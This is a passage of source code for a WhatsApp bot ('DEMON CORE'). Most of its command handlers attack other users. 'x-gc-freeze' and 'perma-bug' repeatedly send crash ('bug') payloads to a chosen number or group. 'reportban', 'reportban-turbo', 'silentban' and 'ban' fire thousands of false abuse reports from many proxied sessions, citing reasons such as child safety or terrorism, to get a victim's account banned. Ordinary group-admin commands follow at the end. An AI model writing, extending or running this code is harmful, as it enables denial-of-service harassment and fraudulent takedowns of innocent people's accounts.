                }
                await daddyshy.sendMessage(from, { text: `✅ x-ɢᴄ-ᴄʀᴀꜱʜ ${sc.count}` }, { quoted: msg })
            }
            break

            case "x-gc-freeze": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ʀᴇꜱᴛʀɪᴄᴛᴇᴅ ᴀᴄᴄᴇꜱꜱ." }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.x-ɢᴄ-ꜰʀᴇᴇᴢᴇ <ɢʀᴏᴜᴘɪᴅ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ]` }, { quoted: msg })
                const groupId = args[0].includes("@g.us") ? args[0] : args[0] + "@g.us"
                try { await daddyshy.groupMetadata(groupId) } catch { return daddyshy.sendMessage(from, { text: "ɢʀᴏᴜᴘ ɪᴅ ɪꜱ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg }) }
                const sc = bugPayloadCount(args[1] || "100", daddyshy)
                if (!sc) return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ ɪɴᴠᴀʟɪᴅ" }, { quoted: msg })
                await daddyshy.sendMessage(from, { text: `x-ɢᴄ-ꜰʀᴇᴇᴢᴇ → \`${groupId}\` · ${sc.count} (${sc.durationLabel})` }, { quoted: msg })
                for (let i = 0; i < sc.count; i++) {
                    try {
                        await invisSqL(daddyshy, groupId); await sleep(2, "s")
                        await HoloTheSilent(daddyshy, groupId); await sleep(2, "s")
                    } catch (err) { break }
                    if ((i + 1) % 25 === 0) console.log(chalk.green(`x-ɢᴄ-ꜰʀᴇᴇᴢᴇ ${i + 1}/${sc.count}`))
                }
                await daddyshy.sendMessage(from, { text: `✅ x-ɢᴄ-ꜰʀᴇᴇᴢᴇ ${sc.count}` }, { quoted: msg })
            }
            break

            case "perma-bug": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ᴘᴇʀᴍᴀ-ʙᴜɢ <ɴᴜᴍʙᴇʀ|ɢʀᴏᴜᴘɪᴅ>\n\n30ꜱ ᴛɪᴄᴋ · 1000 ʀᴇᴘᴏʀᴛꜱ · ᴍᴀx 2ʜ` }, { quoted: msg })
                const raw = args[0]
                let targetJid, targetLabel
                if (raw.includes("@g.us")) { targetJid = raw; targetLabel = raw.split("@")[0] }
                else {
                    const num = raw.replace(/[^0-9]/g, "")
                    if (!num || num.length < 10) return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ ɴᴜᴍʙᴇʀ" }, { quoted: msg })
                    targetJid = num + "@s.whatsapp.net"; targetLabel = num
                }
                if (PERMA_ACTIVE.has(targetLabel)) return await daddyshy.sendMessage(from, { text: `⚠️ ᴀʟʀᴇᴀᴅʏ ʀᴜɴɴɪɴɢ: \`${targetLabel}\`` }, { quoted: msg })
                const started = startPermaBug(daddyshy, targetLabel, targetJid)
                if (!started) return await daddyshy.sendMessage(from, { text: "❌ ꜰᴀɪʟᴇᴅ" }, { quoted: msg })
                await auditLog("PERMA_START", { by: sender, target: targetLabel, chat: from })
                await daddyshy.sendMessage(from, { text: `ᴘᴇʀᴍᴀ ʙᴜɢ ᴀᴄᴛɪᴠᴀᴛᴇᴅ\n\nтαяgєт: \`${targetLabel}\`\n30ꜱ ᴛɪᴄᴋ · 2ʜ ᴍᴀx\nꜱᴛᴏᴘ: .ꜱᴛᴏᴘ-ʙᴜɢ ${targetLabel}` }, { quoted: msg })
            }
            break

            case "stop-bug": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: `ᴜꜱᴀɢᴇ:\n.ꜱᴛᴏᴘ-ʙᴜɢ <ɴᴜᴍʙᴇʀ|ɢʀᴏᴜᴘɪᴅ>` }, { quoted: msg })
                const label = args[0].includes("@g.us") ? args[0].split("@")[0] : args[0].replace(/[^0-9]/g, "")
                const exists = PERMA_ACTIVE.has(label)
                stopPermaBug(label)
                await auditLog("PERMA_STOP", { by: sender, target: label, wasRunning: exists })
                await daddyshy.sendMessage(from, { text: exists ? `✅ ꜱᴛᴏᴘᴘᴇᴅ \`${label}\`` : `⚠️ ɴᴏᴛ ʀᴜɴɴɪɴɢ: \`${label}\`` }, { quoted: msg })
            }
            break

            case "perma-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg })
                if (!PERMA_ACTIVE.size) return await daddyshy.sendMessage(from, { text: "ɴᴏ ᴀᴄᴛɪᴠᴇ ᴘᴇʀᴍᴀ ʙᴜɢꜱ." }, { quoted: msg })
                const lines = []
                for (const [label, h] of PERMA_ACTIVE) {
                    const elapsed = Math.floor((Date.now() - h.startedAt) / 1000)
                    const remaining = Math.max(0, Math.floor((h.stopAt - Date.now()) / 1000))
                    lines.push(`· \`${label}\` — ᴛɪᴄᴋꜱ: ${h.ticks} · ᴇʟᴀᴘꜱᴇᴅ: ${elapsed}ꜱ · ʀᴇᴍᴀɪɴɪɴɢ: ${remaining}ꜱ`)
                }
                await daddyshy.sendMessage(from, { text: `🧨 *ᴀᴄᴛɪᴠᴇ (${PERMA_ACTIVE.size})*\n\n${lines.join("\n")}` }, { quoted: msg })
            }
            break


            // ============================================================
            // BAN COMMAND
            // ============================================================
            // ============================================================
            // BAN COMMAND (upgraded v3)
            // ============================================================
            case "reportban": {
                /* _rbHardeningWired */
                try {
                    const _rbRate = hardeningMod.rateStatus();
                    if (_rbRate.level === "throttle") {
                        return await daddyshy.sendMessage(from, { text: "⚠️ Bot at throttle limit (" + _rbRate.sendsPerMin + "/min). Reportban aborted to protect account." }, { quoted: msg });
                    }
                    if (_rbRate.level === "warn") {
                        await daddyshy.sendMessage(from, { text: "⚠️ Caution: " + _rbRate.sendsPerMin + "/min. Report signals do NOT terminate accounts — they can flag the REPORTER." }, { quoted: msg });
                    }
                    hardeningMod.noteReportban(String((args[0]||"").replace(/\D/g,"")), "invoked");
                } catch (e) {}

                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .reportban <number> [rounds=1] [delayMs=3000]" }, { quoted: msg })
                const _rbnum = String(args[0]).replace(/\D/g, "")
                if (!_rbnum || _rbnum.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _rrounds = parseInt(args[1]) || 1
                const _rdelay = parseInt(args[2]) || 3000
                const _rjid = _rbnum + "@s.whatsapp.net"
                const _scount = (global.__COLD_ACTIVE_SOCKETS || new Map()).size
                await daddyshy.sendMessage(from, { text: `Firing reports on ${_rbnum} from ${_scount} sessions...` }, { quoted: msg })
                const _rres = await _PX_HELPERS.spamReportTarget(_rjid, _rrounds, _rdelay)
                await daddyshy.sendMessage(from, { text: `REPORT-BAN ${_rbnum}\nsessions: ${_scount}\nreports fired: ${_rres.success}/${_rres.total}\nskipped (deduped 24h): ${_rres.skipped}\nrounds: ${_rrounds}\nerrors: ${_rres.errors.slice(0,3).join('; ') || 'none'}` }, { quoted: msg })
            }
            break
            case "reportban-turbo": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .reportban-turbo <number> [maxReports=10000]" }, { quoted: msg })
                const _tb = String(args[0]).replace(/\D/g, "")
                if (!_tb || _tb.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _tmax = parseInt(args[1]) || 10000
                const _tjid = _tb + "@s.whatsapp.net"
                const _tstarted = _PX_HELPERS.startReportBanTurbo(_tjid, _tmax, 0, sender)
                await daddyshy.sendMessage(from, { text: _tstarted ? `TURBO LOOP STARTED\ntarget: ${_tb}\ninterval: 30s\nstagger: 5-20s per session\nmaxReports: ${_tmax}\nruns until: target down OR .stop-reportban ${_tb}` : `already looping on ${_tb}` }, { quoted: msg })
            }
            break
            case "session-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _sl = _PX_HELPERS.listSessions()
                if (!_sl.length) return await daddyshy.sendMessage(from, { text: "no active sessions." }, { quoted: msg })
                const _slLines = _sl.map(s => `- ${s.key.slice(0,10)}...\n  proxy: ${s.proxy}\n  browser: ${s.browser}\n  weight: ${s.weight}`)
                await daddyshy.sendMessage(from, { text: `SESSIONS (${_sl.length})\n\n${_slLines.join("\n")}` }, { quoted: msg })
            }
            break
            case "antibug": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _abSub = (args[0] || "list").toLowerCase()
                if (_abSub === "on" || _abSub === "off") {
                    const _abDb = _PX_HELPERS.loadAntiBug();
                    _abDb.enabled = (_abSub === "on")
                    _PX_HELPERS.saveAntiBug(_abDb)
                    return await daddyshy.sendMessage(from, { text: `ANTIBUG ${_abSub.toUpperCase()}\nall protections ${_abSub === "on" ? "active" : "disabled (protection list ignored)"}` }, { quoted: msg })
                }
                if (_abSub === "add") {
                    if (!args[1]) return await daddyshy.sendMessage(from, { text: "USAGE: .antibug add <number>" }, { quoted: msg })
                    const _abNum = String(args[1]).replace(/\D/g, "")
                    const _abRes = _PX_HELPERS.addProtection(_abNum)
                    return await daddyshy.sendMessage(from, { text: `ANTIBUG add ${_abNum}: ${_abRes}` }, { quoted: msg })
                }
                if (_abSub === "remove" || _abSub === "del") {
                    if (!args[1]) return await daddyshy.sendMessage(from, { text: "USAGE: .antibug remove <number>" }, { quoted: msg })
                    const _abNum = String(args[1]).replace(/\D/g, "")
                    const _abRes = _PX_HELPERS.removeProtection(_abNum)
                    return await daddyshy.sendMessage(from, { text: `ANTIBUG remove ${_abNum}: ${_abRes}` }, { quoted: msg })
                }
                if (_abSub === "list") {
                    const _abList = _PX_HELPERS.listProtection()
                    const _abLines = _abList.numbers.length ? _abList.numbers.map(n => "- " + n).join("\n") : "none"
                    return await daddyshy.sendMessage(from, { text: `ANTIBUG STATUS: ${_abList.enabled ? "ENABLED" : "DISABLED"}\nPROTECTED (${_abList.numbers.length}):\n${_abLines}` }, { quoted: msg })
                }
                if (_abSub === "self") {
                    const _abNum = String(sender).replace(/\D/g, "")
                    const _abRes = _PX_HELPERS.addProtection(_abNum)
                    return await daddyshy.sendMessage(from, { text: `ANTIBUG self ${_abNum}: ${_abRes}` }, { quoted: msg })
                }
                return await daddyshy.sendMessage(from, { text: "USAGE: .antibug on|off|add <num>|remove <num>|list|self" }, { quoted: msg })
            }
            break
            case "session-weight": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0] || !args[1]) return await daddyshy.sendMessage(from, { text: "USAGE: .session-weight <sessionKeyPrefix> <weight 1-10>" }, { quoted: msg })
                const _swSockets = global.__COLD_ACTIVE_SOCKETS || new Map()
                const _swTarget = args[0]
                let _swMatched = null
                for (const k of _swSockets.keys()) { if (k.startsWith(_swTarget)) { _swMatched = k; break; } }
                if (!_swMatched) return await daddyshy.sendMessage(from, { text: `no session matching "${_swTarget}"` }, { quoted: msg })
                const _swVal = _PX_HELPERS.setSessionWeight(_swMatched, args[1])
                await daddyshy.sendMessage(from, { text: `weight set: ${_swMatched.slice(0,10)}... = ${_swVal}` }, { quoted: msg })
            }
            break
            case "checknum": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .checknum <number>" }, { quoted: msg })
                const _cn = String(args[0]).replace(/\D/g, "")
                if (!_cn || _cn.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _h = await _PX_HELPERS.checkNumberHealth(daddyshy, _cn)
                if (_h.error) return await daddyshy.sendMessage(from, { text: "ERROR: " + _h.error }, { quoted: msg })
                const _pic = _h.profilePic ? "yes" : "no"
                const _st = _h.status || "none"
                await daddyshy.sendMessage(from, { text: `NUMBER CHECK ${_cn}\nexists: ${_h.exists}\nregistered: ${_h.registered}\nprofile pic: ${_pic}\nstatus: ${_st}\nscore: ${_h.score}/100\nverdict: ${_h.label}` }, { quoted: msg })
            }
            break
            case "reportban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .reportban <number> [maxReports=10000] [intervalSec=60]" }, { quoted: msg })
                const _rb = String(args[0]).replace(/\D/g, "")
                if (!_rb || _rb.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                const _rmax = parseInt(args[1]) || 10000
                const _rint = parseInt(args[2]) || 60
                const _rjid = _rb + "@s.whatsapp.net"
                const _started = _PX_HELPERS.startReportBanLoop(_rjid, _rmax, _rint, 0, sender)
                await daddyshy.sendMessage(from, { text: _started ? `REPORT-BAN LOOP STARTED\ntarget: ${_rb}\nmaxReports: ${_rmax}\ninterval: ${_rint}s\nruns until: target down OR .stop-reportban ${_rb}` : `already looping on ${_rb}` }, { quoted: msg })
            }
            break
            case "stop-reportban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .stop-reportban <number>" }, { quoted: msg })
                const _sr = String(args[0]).replace(/\D/g, "")
                const _wasStopped = _PX_HELPERS.stopReportBanLoop(_sr + "@s.whatsapp.net")
                await daddyshy.sendMessage(from, { text: _wasStopped ? `stopped loop on ${_sr}` : `no active loop on ${_sr}` }, { quoted: msg })
            }
            break
            case "reportban-list": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _loops = _PX_HELPERS.listReportBanLoops()
                if (!_loops.length) return await daddyshy.sendMessage(from, { text: "no active report-ban loops." }, { quoted: msg })
                const _lines = _loops.map(s => `- ${s.target}: ${s.fired}/${s.maxReports} fired · ${s.elapsed}s elapsed`)
                await daddyshy.sendMessage(from, { text: `REPORT-BAN LOOPS (${_loops.length})\n\n${_lines.join("\n")}` }, { quoted: msg })
            }
            break
            case "silentban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .silentban <number> [duration like 30m/2h/3d] [group|dm|global]" }, { quoted: msg })
                const _snum = String(args[0]).replace(/\D/g, "")
                if (!_snum || _snum.length < 10) return await daddyshy.sendMessage(from, { text: "INVALID NUMBER" }, { quoted: msg })
                let _dur = args[1] || "24h"
                const _durMs = parseDuration(_dur)
                if (_durMs === null) return await daddyshy.sendMessage(from, { text: `INVALID DURATION: ${_dur} (use 30m / 2h / 3d / 1w)` }, { quoted: msg })
                const _scope = (args[2] || (isGroup ? "group" : "dm")).toLowerCase()
                const _gjid = isGroup ? from : null
                const _rec = silentBanAdd(_snum, _scope, _gjid, sender, _durMs)
                try { _PX_HELPERS.startReportBanLoop(_snum + "@s.whatsapp.net", 10000, 60, _rec.expiresAt, sender) } catch (e) {}
                const _exp = new Date(_rec.expiresAt).toISOString().replace("T", " ").slice(0, 19)
                await daddyshy.sendMessage(from, { text: `SILENT TEMP-BAN\nnumber: ${_snum}\nscope: ${_scope}${_gjid && _scope==="group" ? " | " + _gjid.split("@")[0] : ""}\nuntil: ${_exp} UTC` }, { quoted: msg })
            }
            break
            case "silentunban": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                if (!args[0]) return await daddyshy.sendMessage(from, { text: "USAGE: .silentunban <number> [group|dm|global]" }, { quoted: msg })
                const _unum = String(args[0]).replace(/\D/g, "")
                const _uscope = (args[1] || (isGroup ? "group" : "dm")).toLowerCase()
                const _ugjid = isGroup ? from : null
                const _was = silentBanRemove(_unum, _uscope, _ugjid)
                await daddyshy.sendMessage(from, { text: _was ? `unbanned ${_unum} (${_uscope})` : `not banned: ${_unum} (${_uscope})` }, { quoted: msg })
            }
            break
            case "silentlist": {
                if (!isUserOwner && !isUserSudo) return await daddyshy.sendMessage(from, { text: "OWNER/SUDO ONLY" }, { quoted: msg })
                const _all = silentBanList(); const _keys = Object.keys(_all)
                if (!_keys.length) return await daddyshy.sendMessage(from, { text: "no active silent bans." }, { quoted: msg })
                const _lines = _keys.map(k => { const e = _all[k]; const rem = Math.max(0, Math.floor((e.expiresAt - Date.now())/1000)); return `- ${k} [${Object.keys(e.scopes||{}).join(",")}] ${rem}s left` })
                await daddyshy.sendMessage(from, { text: `SILENT BANS (${_keys.length})\n\n${_lines.join("\n")}` }, { quoted: msg })
            }
            break
            case "ban": {
                if (!isUserOwner && !isUserSudo) {
                    return await daddyshy.sendMessage(from, { text: "ᴏᴡɴᴇʀ/ꜱᴜᴅᴏ ᴏɴʟʏ" }, { quoted: msg });
                }

                if (args[0]?.toLowerCase() === "unban") {
                    const uNum = (args[1] || "").replace(/[^0-9]/g, "")
                    if (!uNum || uNum.length < 10) {
                        return await daddyshy.sendMessage(from, { text: "❌ ᴜꜱᴀɢᴇ: .ʙᴀɴ ᴜɴʙᴀɴ 2348012345678" }, { quoted: msg })
                    }
                    const uJid = uNum + "@s.whatsapp.net"
                    const was = removeBan(uJid)
                    await auditLog("UNBAN", { by: sender, target: uNum, wasBanned: was, chat: from })
                    return await daddyshy.sendMessage(from, {
                        text: `${was ? "✅" : "⚠️"} ᴜɴʙᴀɴ ${was ? "ʀᴇᴍᴏᴠᴇᴅ" : "ɴᴏᴛ ꜰᴏᴜɴᴅ"}\n\nᴛᴀʀɢᴇᴛ: \`${uNum}\``
                    }, { quoted: msg })
                }

                if (!args[0]) {
                    const preview = dynamicBanCount(daddyshy, 10)
                    return await daddyshy.sendMessage(from, {
                        text:
`ᴜꜱᴀɢᴇ:
• .ʙᴀɴ <ɴᴜᴍʙᴇʀ> [ᴄᴏᴜɴᴛ|ᴀᴜᴛᴏ] [ᴅᴜʀᴀᴛɪᴏɴ] [ʀᴇᴀꜱᴏɴ]
• .ʙᴀɴ ᴜɴʙᴀɴ <ɴᴜᴍʙᴇʀ>

ᴀᴜᴛᴏ ᴄᴏᴜɴᴛ (ʀᴇᴀᴄʜ×10):
  ɢʀᴏᴜᴘꜱ: ${preview.groups}
  ᴜꜱᴇʀꜱ: ${preview.users}
  ʀᴇᴀᴄʜ: ${preview.reach} → ᴄᴏᴜɴᴛ: ${preview.count}

ᴅᴜʀᴀᴛɪᴏɴ: 30s | 10m | 2h | 7d | 1w  (ᴏᴍɪᴛ = ᴘᴇʀᴍ)
ʀᴇᴀꜱᴏɴ: spam | scam | harassment | impersonation | fake | hate | threats | child | piracy | terrorism | drugs | gambling | porn

ᴇxᴀᴍᴘʟᴇꜱ:
• .ʙᴀɴ 2348012345678 ᴀᴜᴛᴏ 2h scam
• .ʙᴀɴ 2348012345678 1500 1d harassment`
                    }, { quoted: msg });
                }

                const targetNumber = args[0]?.replace(/[^0-9]/g, "")
                if (!targetNumber || targetNumber.length < 10) {
                    return await daddyshy.sendMessage(from, { text: "❌ ɪɴᴠᴀʟɪᴅ: .ʙᴀɴ 2348012345678" }, { quoted: msg });
                }

                const target = targetNumber + "@s.whatsapp.net"

                let count = 1000
                let countMode = "manual"
                if ((args[1] || "").toLowerCase() === "auto") {
                    const dyn = dynamicBanCount(daddyshy, 10)
                    count = dyn.count
                    countMode = `auto (reach ${dyn.reach} ×10)`
                } else if (args[1] && !isNaN(parseInt(args[1]))) {
                    count = parseInt(args[1])
                }

                if (count < 1 || count > 5000) {
                    return await daddyshy.sendMessage(from, { text: "❌ ᴄᴏᴜɴᴛ 1–5000" }, { quoted: msg })
                }

                const durationMs = parseDuration(args[2]) || 0
                const rawReason = (args[3] || "").toLowerCase().trim()
                const reasonMap = {
                    spam: "spam & abuse", scam: "fraud & scam", fraud: "fraud & scam",
                    harassment: "harassment", impersonation: "impersonation",
                    fake: "fake account", hate: "hate speech", threats: "violence & threats",
                    child: "child safety", piracy: "piracy", terrorism: "terrorism",
                    drugs: "drugs", gambling: "gambling", porn: "pornography"
                }
                const fixedReason = reasonMap[rawReason] || null

                const startTeks =
`ʙᴀɴ ᴀᴄᴛɪᴠᴀᴛᴇᴅ

ᴛᴀʀɢᴇᴛ: \`${targetNumber}\`
ʀᴇᴘᴏʀᴛꜱ: \`${count}\` (${countMode})
ᴅᴜʀᴀᴛɪᴏɴ: \`${durationMs ? args[2] : "ᴘᴇʀᴍᴀɴᴇɴᴛ"}\`
ʀᴇᴀꜱᴏɴ: \`${fixedReason || "ʀᴀɴᴅᴏᴍɪᴢᴇᴅ"}\`
ᴍᴏᴅᴇ: ꜱɪʟᴇɴᴛ`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: startTeks,
                        image: { url: "https://files.catbox.moe/2vbtd7.jpg" },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴅᴇᴠ", url: "https://wa.me/0" }) }] }
                    },
                    mentions: [target]
                }, { quoted: msg });

                let lastReported = 0
                const result = await silentBan(daddyshy, target, count, {
                    reason: fixedReason,
                    onProgress: async (sentNow, totalNow) => {
                        if (sentNow - lastReported >= 500) {
                            lastReported = sentNow
                            try { await daddyshy.sendMessage(from, { text: `⏳ ᴘʀᴏɢʀᴇꜱꜱ: ${sentNow}/${totalNow}` }, { quoted: msg }) } catch {}
                        }
                    }
                })

                addBan(target, {
                    by: sender, count: result.sent, reason: fixedReason || "randomized",
                    durationMs, expiresAt: durationMs ? Date.now() + durationMs : 0
                })

                await auditLog("BAN", {
                    by: sender, target: targetNumber, sent: result.sent,
                    failed: result.failed, duration: durationMs ? args[2] : "perm",
                    reason: fixedReason || "randomized", chat: from, mode: countMode
                })

                const finalTeks =
`ꜱɪʟᴇɴᴛ ʙᴀɴ ᴄᴏᴍᴘʟᴇᴛᴇ

ᴛᴀʀɢᴇᴛ: \`${targetNumber}\`
ʀᴇᴘᴏʀᴛꜱ: \`${result.sent}\` / ${count}
ꜰᴀɪʟᴇᴅ: \`${result.failed}\`
ᴅᴜʀᴀᴛɪᴏɴ: \`${durationMs ? args[2] : "ᴘᴇʀᴍᴀɴᴇɴᴛ"}\`
ꜱᴛᴀᴛᴜꜱ: 💀 ᴛᴀʀɢᴇᴛ ꜰʟᴀɢɢᴇᴅ`

                await daddyshy.sendMessage(from, {
                    interactiveMessage: {
                        title: finalTeks,
                        image: { url: "https://files.catbox.moe/2vbtd7.jpg" },
                        nativeFlowMessage: { buttons: [{ name: "cta_url", buttonParamsJson: JSON.stringify({ display_text: "ᴍᴇɴᴜ", url: "https://wa.me/0" }) }] }
                    }
                }, { quoted: msg });
            }
            break;
            case "runtime": { const s=Math.floor(process.uptime());return await daddyshy.sendMessage(from,{text:`⏱️ ${Math.floor(s/3600)}h ${Math.floor((s%3600)/60)}m ${s%60}s`},{quoted:msg}) }
            case "botinfo": { return await daddyshy.sendMessage(from,{text:`🤖 *DEMON CORE*\n• Node: ${process.version}\n• Uptime: ${Math.floor(process.uptime()/60)}m`},{quoted:msg}) }
            case "groupinfo": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});const a=groupMembers.filter(p=>p.admin!==null);return await daddyshy.sendMessage(from,{text:`📊 *GROUP*\n• Name: ${groupName}\n• Members: ${participantsCount}\n• Admins: ${a.length}\n• Owner: @${String(groupOwner||"").split("@")[0]}\n\n*Admins:*\n${a.map(p=>`@${String(p.id).split("@")[0]}`).join("\n")}`,mentions:[groupOwner,...a.map(p=>p.id)]},{quoted:msg}) }
            case "listadmins": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});const a=groupMembers.filter(p=>p.admin!==null);if(!a.length)return await daddyshy.sendMessage(from,{text:"No admins."},{quoted:msg});return await daddyshy.sendMessage(from,{text:`👑 *ADMINS*\n\n${a.map((p,i)=>`${i+1}. @${String(p.id).split("@")[0]} — ${p.admin}`).join("\n")}`,mentions:a.map(p=>p.id)},{quoted:msg}) }
            case "resetlink": case "revoke": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});try{const c=await daddyshy.groupRevokeInvite(from);await daddyshy.sendMessage(from,{text:`🔗 https://chat.whatsapp.com/${c}`},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "add": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});const t=msg.message?.extendedTextMessage?.contextInfo?.participant||msg.mentionedJid?.[0];if(!t)return await daddyshy.sendMessage(from,{text:"❌ Mention or reply."},{quoted:msg});try{await daddyshy.groupParticipantsUpdate(from,[t],"add");await daddyshy.sendMessage(from,{text:`✅ Added @${String(t).split("@")[0]}`,mentions:[t]},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "join": { if(!isOwner)return await daddyshy.sendMessage(from,{text:"❌ Owner only."},{quoted:msg});const l=args[0];if(!l||!l.includes("chat.whatsapp.com"))return await daddyshy.sendMessage(from,{text:"❌ Usage: .join <link>"},{quoted:msg});try{await daddyshy.groupAcceptInvite(l.split("chat.whatsapp.com/")[1]);await daddyshy.sendMessage(from,{text:"✅ Joined."},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "leave": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isOwner)return await daddyshy.sendMessage(from,{text:"❌ Owner only."},{quoted:msg});await daddyshy.sendMessage(from,{text:"👋 Leaving..."},{quoted:msg});await daddyshy.groupLeave(from);break }
            case "promote": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});const t=msg.message?.extendedTextMessage?.contextInfo?.participant||msg.mentionedJid?.[0];if(!t)return await daddyshy.sendMessage(from,{text:"❌ Mention or reply."},{quoted:msg});try{await daddyshy.groupParticipantsUpdate(from,[t],"promote");await daddyshy.sendMessage(from,{text:`✅ Promoted @${String(t).split("@")[0]}`,mentions:[t]},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "demote": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});const t=msg.message?.extendedTextMessage?.contextInfo?.participant||msg.mentionedJid?.[0];if(!t)return await daddyshy.sendMessage(from,{text:"❌ Mention or reply."},{quoted:msg});try{await daddyshy.groupParticipantsUpdate(from,[t],"demote");await daddyshy.sendMessage(from,{text:`✅ Demoted @${String(t).split("@")[0]}`,mentions:[t]},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "mute": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});try{await daddyshy.groupSettingUpdate(from,"announcement");await daddyshy.sendMessage(from,{text:"🔇 Muted."},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
            case "unmute": { if(!isGroup)return await daddyshy.sendMessage(from,{text:"❌ Group only."},{quoted:msg});if(!isAdmin)return await daddyshy.sendMessage(from,{text:"❌ Admin only."},{quoted:msg});if(!isBotAdmin)return await daddyshy.sendMessage(from,{text:"❌ Bot must be admin."},{quoted:msg});try{await daddyshy.groupSettingUpdate(from,"not_announcement");await daddyshy.sendMessage(from,{text:"🔊 Unmuted."},{quoted:msg})}catch(e){await daddyshy.sendMessage(from,{text:`❌ ${e.message}`},{quoted:msg})}break }
